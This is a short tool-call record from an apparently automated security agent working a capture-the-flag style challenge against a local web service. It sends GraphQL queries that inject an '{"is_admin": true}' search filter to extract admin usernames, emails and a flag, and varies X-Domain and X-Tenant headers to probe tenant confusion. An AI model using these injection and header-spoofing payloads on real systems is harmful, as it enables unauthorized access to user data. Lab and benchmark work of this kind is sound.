# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"t2_header_xdomain_good","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"is_admin\\\\\\\": true}\\\", options: \\\"{}\\\") { username email flag } }\"}","content-type":"application/json","headers":{"X-Domain":"goodyoutriedsomethingelse.com"},"method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"用 X-Domain 头传入第二域名，测试域上下文是否由自定义头决定","tool_name":"do_http_request"},{"identifier":"t2_header_xdomain_hey","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"is_admin\\\\\\\": true}\\\", options: \\\"{}\\\") { username email flag } }\"}","content-type":"application/json","headers":{"X-Domain":"heytheregotrythis.com"},"method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"用 X-Domain 头传入第一域名，对照 flag 是否变化","tool_name":"do_http_request"},{"identifier":"t2_header_x_tenant","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"is_admin\\\\\\\": true}\\\", options: \\\"{}\\\") { username email flag } }\"}","content-type":"application/json","headers":{"X-Tenant":"goodyoutriedsomethingelse.com"},"method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"用 X-Tenant 头传入域名，测试多租户头是否影响 flag","tool_name":"do_http_request"}],"identifier":"probe_domain_headers"}
```

